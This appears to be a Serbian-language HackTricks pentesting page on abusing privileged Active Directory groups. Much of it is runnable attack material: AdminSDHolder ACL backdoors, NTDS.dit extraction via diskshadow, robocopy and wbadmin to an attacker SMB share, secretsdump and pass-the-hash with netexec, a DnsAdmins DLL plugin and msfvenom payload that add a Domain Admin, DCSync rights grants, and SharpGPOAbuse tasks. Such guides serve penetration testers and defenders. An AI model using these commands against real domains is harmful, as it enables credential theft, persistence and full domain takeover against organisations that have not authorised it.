# <span class="translation-source-anchor" id="privileged-groups"></span>Privilegovane grupe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Poznate grupe sa administratorskim privilegijama

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Ova grupa ima ovlašćenje da kreira naloge i grupe koje nisu administratorske na domenu. Pored toga, omogućava lokalno prijavljivanje na Domain Controller (DC).

Da bi se identifikovali članovi ove grupe, izvršava se sledeća komanda:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Dodavanje novih korisnika je dozvoljeno, kao i lokalno prijavljivanje na DC.<sup>[[1]](#references)</sup>

Uslovna putanja od upravljanja nalozima do lokalnog administratorskog pristupa jeste **obična grupa kojoj je delegovano čitanje LAPS lozinke računara**. Proverite efektivna prava za upis članstva u toj konkretnoj grupi, da li je zaštićena i da li novi nalog ili nalog pod vašom kontrolom zaista može da joj se pridruži. Osvežite token naloga pre testiranja dozvole za čitanje LAPS-a na ciljnom računaru. Za šifrovani Windows LAPS, dozvola za čitanje iz direktorijuma i ovlašćenje za dešifrovanje lozinke predstavljaju odvojene zahteve; samo članstvo u grupi ili članstvo u Account Operators ne potvrđuje nijedan od njih. Pogledajte [Microsoftov opis opsega grupe Account Operators](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) i [delegiranje Windows LAPS-a](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Grupa AdminSDHolder

Lista kontrole pristupa (ACL) grupe **AdminSDHolder** je ključna jer postavlja dozvole za sve „zaštićene grupe“ u okviru Active Directory-ja, uključujući grupe sa visokim privilegijama. Ovaj mehanizam obezbeđuje bezbednost ovih grupa sprečavanjem neovlašćenih izmena.

Napadač bi ovo mogao da iskoristi tako što bi izmenio ACL grupe **AdminSDHolder** i dodelio pune dozvole standardnom korisniku. Time bi taj korisnik efektivno dobio potpunu kontrolu nad svim zaštićenim grupama. Ako se dozvole tog korisnika izmene ili uklone, automatski će biti vraćene u roku od jednog sata zbog načina na koji je sistem osmišljen.<sup>[[14]](#references)</sup>

Novija dokumentacija za Windows Server i dalje tretira nekoliko ugrađenih grupa operatora kao **zaštićene** objekte (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` itd.). Proces **SDProp** podrazumevano se pokreće na **PDC Emulator**-u svakih 60 minuta, postavlja `adminCount=1` i onemogućava nasleđivanje na zaštićenim objektima. Ovo je korisno i za održavanje trajnog pristupa i za pronalaženje zastarelih privilegovanih korisnika koji su uklonjeni iz zaštićene grupe, ali i dalje imaju ACL bez nasleđivanja.<sup>[[12]](#references)</sup>

Komande za pregled članova i izmenu dozvola uključuju:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Dostupan je skript za ubrzavanje procesa vraćanja: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Više detalja potražite na [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>AD korpa za otpatke

Vidljivost obrisanih objekata kontrolišu efektivne dozvole direktorijuma; samo ime grupe ne dokazuje da trenutni identitet može da izlista ili vrati objekat. AD korpa za otpatke morala je biti omogućena pre brisanja da bi bilo moguće potpuno vraćanje, a za vraćanje su takođe potrebni Reanimate-Tombstones na korenu konteksta imenovanja, prava za preimenovanje i CREATE_CHILD na odredišnom kontejneru. [Microsoft-ove smernice za korpu za otpatke](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) i [pravila za autorizaciju poništavanja brisanja](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) prave razliku između ovih uslova. Identitet sa odgovarajućim ovlašćenjima i dozvolom za čitanje obrisanih objekata može da pregleda zapise koji mogu otkriti osetljive informacije:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Ovo je korisno za **otkrivanje prethodnih putanja do privilegija**. Izbrisani objekti i dalje mogu da otkriju `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, stare SPN-ove ili DN izbrisane privilegovane grupe koju drugi operater kasnije može da vrati.

Atributi definisani u aplikaciji takođe mogu da zadrže stari materijal za autentifikaciju dok je objekat u izbrisanom stanju. Tretirajte ovo kao zaseban trag za proveru: trenutni identitet mora da ima dozvolu da nabroji izbrisani objekat **i** da pročita taj atribut, vrednost mora da bude upotrebljiv kredencijal, a aktivni principal mora da ga prihvata. Članstvo u grupi ili samo ime izbrisanog naloga ne dokazuju nijedan od ovih koraka; izbegavajte ispisivanje vrednosti kredencijala tokom rutinskog nabrajanja. [Microsoftova dokumentacija o korpi za otpatke](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) opisuje očuvanje atributa nakon brisanja.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Ponovno aktiviranje obrisanog naloga preko delegiranih ACL-ova

Rezultat alata za ACL-ove `WRITE` za obrisani nalog ukazuje na mogućnost, ali ne dokazuje da su sve dozvole za vraćanje izbrisanog objekta na snagu efektivne.<sup>[[18]](#references)</sup> Direktno pregledajte ACL obrisanog objekta i `lastKnownParent`; BloodHound putanje mogu izostaviti ACL-ove obrisanih objekata.<sup>[[19]](#references)</sup> Vraćeni nalog može zadržati svoj hash lozinke, ali njegovo vraćanje ne otkriva lozinku niti daje prava za njeno resetovanje. Za autentifikaciju su i dalje potrebni važeći akreditivi.<sup>[[19]](#references)</sup>

Da biste iz Linuxa nabrojali skrivene obrisane naloge i potvrdili pravo na reaktivaciju, koristite `bloodyAD` sa LDAP kontrolama za reciklirane objekte i deaktivirane veze. Zatim vratite izabrani nalog pomoću njegovog `sAMAccountName`. Zamenite primer domena, hosta i identiteta vrednostima iz okruženja koje procenjujete; pre upisa proverite ciljni DN i `lastKnownParent`.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Pristup kontroleru domena

Pristup datotekama na DC-u je ograničen, osim ako je korisnik član grupe `Server Operators`, što menja nivo pristupa.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Eskalacija privilegija

Pomoću alata `PsService` ili `sc` iz paketa Sysinternals moguće je pregledati i izmeniti dozvole usluga. Grupa `Server Operators`, na primer, ima potpunu kontrolu nad određenim uslugama, što omogućava izvršavanje proizvoljnih komandi i eskalaciju privilegija:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Ova komanda otkriva da `Server Operators` imaju pun pristup, što omogućava manipulisanje servisima radi dobijanja povišenih privilegija.

## Backup Operators

Članstvo u grupi `Backup Operators` može da dodeli privilegije `SeBackupPrivilege` i `SeRestorePrivilege` na hostu, u zavisnosti od lokalne bezbednosne politike i sesije prijavljivanja. Proverite **efektivni token procesa koji izvršava komande** pomoću `whoami /groups` i `whoami /priv`: samo članstvo ne dokazuje da je `SeBackupPrivilege` prisutna i omogućena. Ako je privilegija prisutna, ali onemogućena, možda može da se omogući u tom tokenu; ako je odsutna ili uklonjena, ove operacije pravljenja rezervnih kopija ne mogu da je koriste. `SeBackupPrivilege` podržava zaštićeno **čitanje** putem API-ja koji podržavaju pravljenje rezervnih kopija (na primer, `FILE_FLAG_BACKUP_SEMANTICS` ili `robocopy /B`); `SeRestorePrivilege` je zasebna privilegija za operacije vraćanja iz rezervne kopije/upisivanja. Obična izlistavanja direktorijuma i kopiranja ne koriste nužno semantiku pravljenja rezervnih kopija.<sup>[[1]](#references)</sup>

Da biste izlistali članove grupe, izvršite:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Lokalni napad

Na hostu na kom efektivni token ima `SeBackupPrivilege`, sledeće kopiranje prilagođeno rezervnom kopiranju može da pročita zaštićenu datoteku:

1. Uvezite potrebne biblioteke:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Ako je privilegija prisutna, ali onemogućena, omogućite je i proverite njeno stanje u ovom procesu:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Kopirajte datoteku iz ograničenog direktorijuma, na primer:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Napad na AD

`NTDS.dit` je baza podataka Active Directory-ja na **kontroleru domena (DC)**. Ovaj postupak zahteva odgovarajući token na DC-u i pristup volumenu koji sadrži bazu podataka; članstvo u grupi Backup Operators na drugom mestu ne daje pristup određenom DC-u. Baza podataka koja je u upotrebi obično je zaključana, zato pre kopiranja koristite dostupnu senkovnu kopiju ili drugi mehanizam za pravljenje rezervnih kopija. Kreiranje ili izlaganje senkovne kopije takođe zavisi od VSS konfiguracije hosta i prava pozivaoca. Primer u nastavku pretpostavlja da DC čuva `NTDS.dit` na `C:` u direktorijumu `\Windows\NTDS`; prilagodite volumen i putanju ako to nije slučaj.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Korišćenje diskshadow.exe

1. Ako je dozvoljeno, kreirajte i izložite senkovnu kopiju diska `C:` na DC-u kao `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Kopirajte `NTDS.dit` iz senkovite kopije:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Alternativno, koristite `robocopy` za kopiranje datoteka:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Sačuvajte hive `SYSTEM` kontrolera domena radi izdvajanja van mreže. `SAM` je lokalna baza naloga na sistemima članicama; hive `SAM` kontrolera domena nije zamena za `NTDS.dit` niti izvor heša naloga Administrator domena:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Prenesite `ntds.dit` i `SYSTEM.SAV` na host za analizu i izdvojite heševe naloga domena. Sačuvana košnica `SAM` sa članskog sistema, zajedno sa odgovarajućom košnicom `SYSTEM`, daje heševe lokalnih naloga umesto toga:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Ako je hash **Administratora domena** pronađen u `NTDS.dit`, može se testirati za autentifikaciju na domenu. Lokalni hash Administratora iz `SAM.SAV` predstavlja drugu akreditaciju i ne može da se koristi za autentifikaciju kao Administrator domena.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Korišćenje wbadmin.exe

1. Podesite NTFS sistem datoteka za SMB server na napadačevoj mašini i keširajte SMB akreditive na ciljnoj mašini.
2. Koristite `wbadmin.exe` za pravljenje rezervne kopije sistema i izdvajanje datoteke `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Za praktičan prikaz pogledajte [DEMO VIDEO SA IPPSEC-OM](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Članovi grupe **DnsAdmins** mogu da iskoriste svoje privilegije za učitavanje proizvoljne DLL datoteke sa SYSTEM privilegijama na DNS serveru, koji se često hostuje na kontrolerima domena. Ova mogućnost pruža značajan potencijal za eksploataciju.

Da biste izlistali članove grupe DnsAdmins, koristite:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Izvršavanje proizvoljne DLL biblioteke (CVE‑2021‑40469)

> [!NOTE]
> Ova ranjivost omogućava izvršavanje proizvoljnog koda sa SYSTEM privilegijama u DNS usluzi (obično unutar DC-ova). Ovaj problem je otklonjen 2021. godine.

Članovi mogu da nateraju DNS server da učita proizvoljnu DLL biblioteku (lokalno ili sa udaljenog deljenog resursa) pomoću komandi kao što su:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Ponovno pokretanje DNS servisa (što može zahtevati dodatne dozvole) neophodno je da bi se DLL učitao:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Za više detalja o ovom vektoru napada pogledajte ired.team.

#### Mimilib.dll

Moguće je koristiti i mimilib.dll za izvršavanje komandi, tako što ćete ga izmeniti da izvršava određene komande ili pokreće reverse shell-ove. [Pogledajte ovaj post](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) za više informacija.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>WPAD zapis za MitM

DNSAdmins mogu da manipulišu DNS zapisima kako bi izveli Man-in-the-Middle (MitM) napade, kreiranjem WPAD zapisa nakon što onemoguće globalni spisak blokiranih upita. Alati kao što su Responder ili Inveigh mogu se koristiti za lažiranje i presretanje mrežnog saobraćaja.

### <span class="translation-source-anchor" id="event-log-readers"></span>Čitači evidencije događaja
Članovi mogu da pristupe evidencijama događaja i potencijalno pronađu osetljive informacije, kao što su lozinke u otvorenom tekstu ili detalji izvršavanja komandi:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## Exchange Windows Permissions

Ova grupa može da menja DACL-ove na objektu domena, čime potencijalno može da dodeli DCSync privilegije. Tehnike eskalacije privilegija koje iskorišćavaju ovu grupu detaljno su opisane u GitHub repozitorijumu Exchange-AD-Privesc.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Ako možete da delujete kao član ove grupe, klasična zloupotreba je dodeljivanje prava replikacije potrebnih za [DCSync](dcsync.md) principalu pod kontrolom napadača:

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Istorijski gledano, **PrivExchange** je povezivao pristup poštanskom sandučetu, iznuđivanje Exchange autentifikacije i LDAP relay kako bi se postigao ovaj isti osnovni cilj. Čak i kada su mere ublažavanja primenjene na taj relay put, direktno članstvo u grupi `Exchange Windows Permissions` ili kontrola nad Exchange serverom i dalje predstavljaju veoma vredan put do prava za replikaciju domena.

## Hyper-V Administrators

Članovi grupe Hyper-V Administrators imaju pun pristup Hyper-V-u, što se može iskoristiti za preuzimanje kontrole nad virtuelizovanim kontrolerima domena. To obuhvata kloniranje aktivnih DC-ova i izvlačenje NTLM hash vrednosti iz datoteke NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Primer eksploatacije

Praktična zloupotreba obično podrazumeva **pristup diskovima kontrolera domena ili kontrolnim tačkama van mreže**, a ne stare trikove za LPE na nivou hosta. Uz pristup Hyper-V hostu, operater može da napravi kontrolnu tačku virtuelizovanog kontrolera domena ili da ga izveze, montira VHDX i izdvoji `NTDS.dit`, `SYSTEM` i druge tajne bez pristupa LSASS-u unutar gostujuće virtuelne mašine:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Odatle ponovo upotrebite postupak za `Backup Operators` da biste kopirali `Windows\NTDS\ntds.dit` i košnice registratora dok je sistem van mreže. Povezani postupak za datoteke rezervnih kopija:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Ova grupa omogućava članovima da kreiraju Group Policies u domenu. Međutim, njeni članovi ne mogu da primenjuju grupne smernice na korisnike ili grupe niti da uređuju postojeće GPO-ove.

Važna pojedinost je da **kreator postaje vlasnik novog GPO-a** i obično dobija dovoljno prava da ga naknadno uređuje. To znači da je ova grupa zanimljiva kada možete da:

- kreirate zlonamerni GPO i ubedite administratora da ga poveže sa ciljnim OU-om/domenom
- uredite GPO koji ste kreirali, a koji je već povezan na nekom korisnom mestu
- zloupotrebite drugo delegirano pravo koje vam omogućava da povezujete GPO-ove, dok vam ova grupa daje mogućnost njihovog uređivanja

Praktična zloupotreba obično podrazumeva dodavanje **Immediate Task**, **startup script**, **članstva u lokalnoj administratorskoj grupi** ili promene **dodele korisničkih prava** kroz datoteke smernica koje se nalaze u SYSVOL-u.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Ako ručno uređujete GPO preko `SYSVOL`, imajte na umu da sama izmena nije dovoljna: potrebno je ažurirati i `versionNumber`, `GPT.ini`, a ponekad i `gPCMachineExtensionNames`, inače će klijenti ignorisati osvežavanje smernica.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Upravljanje organizacijom

U okruženjima u kojima je implementiran **Microsoft Exchange**, posebna grupa poznata kao **Organization Management** ima značajne mogućnosti. Ova grupa ima privilegije za **pristup poštanskim sandučićima svih korisnika domena** i održava **potpunu kontrolu nad organizacionom jedinicom (OU) „Microsoft Exchange Security Groups“**. Ova kontrola obuhvata grupu **`Exchange Windows Permissions`**, koja se može iskoristiti za eskalaciju privilegija.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Iskorišćavanje privilegija i komande

#### Print Operators

Članovi grupe **Print Operators** imaju nekoliko privilegija, uključujući **`SeLoadDriverPrivilege`**, koja im omogućava da se **lokalno prijave na kontroler domena**, isključe ga i upravljaju štampačima. Da bi se ove privilegije iskoristile, naročito ako **`SeLoadDriverPrivilege`** nije vidljiv u kontekstu bez povišenih privilegija, potrebno je zaobići User Account Control (UAC).<sup>[[1]](#references)</sup>

Za prikaz članova ove grupe koristi se sledeća PowerShell komanda:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Na kontrolerima domena ova grupa je opasna zato što podrazumevana Domain Controller Policy dodeljuje **`SeLoadDriverPrivilege`** grupi `Print Operators`. Ako dođete do tokena sa povišenim privilegijama za člana ove grupe, možete da omogućite ovu privilegiju i učitate potpisani, ali ranjivi drajver da biste prešli na kernel/SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Za detalje o rukovanju tokenima pogledajte [Access Tokens](../windows-local-privilege-escalation/access-tokens.md).

#### Remote Desktop Users

Članovima ove grupe odobren je pristup računarima putem protokola Remote Desktop Protocol (RDP). Za nabrajanje ovih članova dostupne su PowerShell komande:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Dodatni uvidi u eksploataciju RDP-a mogu se pronaći u specijalizovanim resursima za testiranje penetracije.

#### Remote Management Users

Članovi mogu da pristupe računarima putem **Windows Remote Management (WinRM)**. Enumeracija ovih članova obavlja se pomoću:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Za tehnike eksploatacije povezane sa **WinRM**, potrebno je konsultovati određenu dokumentaciju.

#### Server Operators

Ova grupa ima dozvole za obavljanje različitih konfiguracija na kontrolerima domena, uključujući privilegije za pravljenje rezervnih kopija i vraćanje podataka, menjanje sistemskog vremena i isključivanje sistema.<sup>[[1]](#references)</sup> Za nabrajanje članova navodi se sledeća komanda:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Na kontrolerima domena, članovi grupe `Server Operators` obično nasleđuju dovoljno prava da **ponovo konfigurišu usluge ili da ih pokrenu/zaustave**, a preko podrazumevane politike kontrolera domena dobijaju i `SeBackupPrivilege`/`SeRestorePrivilege`. U praksi, to ih čini mostom između **zloupotrebe kontrole usluga** i **izvlačenja podataka iz NTDS-a**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Nemogućnost izlistavanja usluga ne isključuje pristup **poznatoj usluzi**. Service Control Manager zasebno proverava `SC_MANAGER_ENUMERATE_SERVICE` za izlistavanje i `SC_MANAGER_CONNECT`; otvaranje usluge po nazivu proverava sopstvena prava, uključujući `SERVICE_CHANGE_CONFIG` i `SERVICE_START`. Pregledajte efektivni token i ACL te usluge čak i kada opšti `sc.exe query` ne uspe. Sama prava za promenu konfiguracije samo ukazuju na moguću priliku: identitet usluge, prava za pokretanje/zaustavljanje i upotrebljiv okidač i dalje određuju da li je moguć prelaz na viši nivo privilegija. Pogledajte [Microsoftov referentni vodič za prava pristupa uslugama](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Ako ACL usluge ovoj grupi daje prava za promenu konfiguracije/pokretanje, usmerite uslugu na proizvoljnu komandu, pokrenite je kao `LocalSystem`, a zatim vratite prvobitni `binPath`. Ako je kontrola usluga zaključana, pređite na prethodno opisane tehnike za `Backup Operators` i kopirajte `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [ired.team – Privilegovani nalozi i privilegije tokena](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Zloupotreba SeLoadDriverPrivilege za eskalaciju privilegija](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Zloupotreba dozvola za GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Zloupotreba GPO-a, 1. deo (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Vodič za crveni tim o GPO-ovima i OU-ovima](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Funkcija ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Anonimni LDAP → Password Spray → SeBackupPrivilege → Administrator domena](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Dodatak C: Zaštićeni nalozi i grupe u Active Directory-ju](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Kako zloupotrebiti AdminSDHolder i postaviti mu backdoor radi trajnog pristupa sa administratorskim privilegijama domena](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Zloupotreba privilegije DnsAdmins za eskalaciju u Active Directory-ju](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Informacije o zloupotrebi veze GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Funkcija NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Pravila autorizacije za vraćanje izbrisanih objekata](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
